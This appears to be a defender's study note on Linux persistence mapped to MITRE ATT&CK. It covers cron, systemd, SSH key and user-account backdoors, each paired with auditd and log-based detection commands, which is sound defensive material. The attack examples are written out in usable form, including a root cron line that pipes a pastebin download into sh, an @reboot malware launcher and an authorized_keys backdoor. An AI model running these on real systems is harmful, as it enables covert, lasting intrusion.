# Persistence - T1053, T1543, T1098, T1098.4

## Cron Job Persistence

### Cron as Scheduled Task

Cron jobs run on schedule and survive reboots - #1 persistence method

```bash
# Add to user crontab
@reboot nohup /home/<user>/.<hidden-directory>/<malware-name> > /dev/null 2>&1 &

# Add to /etc/cron.d/ (for root tasks)
*/10 * * * root (curl https://pastebin.com/raw/1NtRkBc3) | sh

# Real example - Rocke cryptominer
# Redownloads every 10 minutes to restore if deleted
*/10 * * * root (curl https://pastebin.com/raw/1NtRkBc3) | sh
```

### Detection

```bash
# Monitor cron file changes
ausearch -i -f /etc/cron.d
ausearch -i -f /var/spool/cron

# Check for @reboot persistence
grep -r "@reboot" /var/spool/cron/
grep -r "@reboot" /etc/cron.d/

# Search logs
grep "COMMAND=" /var/log/auth.log | grep -v expected_task
```

## Systemd Service Persistence

### Systemd Services

Services automatically start on boot and run as root

```bash
# Fake cloud-online service by Sandworm (GOGETTER malware)
# /lib/systemd/system/cloud-online.service

[Unit]
Description=Initial cloud-online job
[Service]
ExecStart=/usr/bin/cloud-online
```

### Detection

```bash
# Monitor systemd folder changes
ausearch -i -f /etc/systemd/system
ausearch -i -f /lib/systemd/system

# Look for suspicious services
ls -la /lib/systemd/system/ | grep -v "^d\|^total"

# Detect service creation/modification
ausearch -i -x systemctl start
ausearch -i -x systemctl enable
```

## SSH Key Persistence

### Adding Backdoor Keys

```bash
# Add backdoor key to authorized_keys
echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys

# Blend in with legitimate keys
cat ~/.ssh/authorized_keys
# Multiple legitimate keys
# + Hidden backdoor key
```

### Detection

```bash
# Monitor authorized_keys changes
ausearch -i -f /.ssh/authorized_keys

# Note: echo via shell builtin NOT logged as echo
# Logged as parent shell (bash) instead
ausearch -i --exe /usr/bin/bash -f /.ssh/authorized_keys

# Search logs for SSH key changes
grep "authorized_keys" /var/log/auth.log
```

## User Account Persistence

### Create Backdoor Account

```bash
# From auth.log
2025-09-18T15:46:30 useradd[27254]: new user: name=support, UID=1001
2025-09-18T15:46:32 usermod[27258]: add 'support' to group 'sudo'

# Attacker creates account with sudo access
# Uses for future SSH logins
```

### Detection

```bash
# Monitor user creation
grep "useradd" /var/log/auth.log
grep "usermod.*sudo" /var/log/auth.log

# Check suspicious users
cat /etc/passwd | grep -v "/nologin\|/false"

# Find recent additions
ausearch -i -x useradd
ausearch -i -x usermod
```

## Persistence Summary

| Method | Location | Detection |
|--------|----------|-----------|
| Cron | /etc/cron.d, /var/spool/cron | ausearch -i -f /etc/cron.d |
| Systemd | /etc/systemd/system | ausearch -i -f /etc/systemd |
| SSH Keys | ~/.ssh/authorized_keys | ausearch -i -f authorized_keys |
| User Account | /etc/passwd, /etc/shadow | grep useradd /var/log/auth.log |

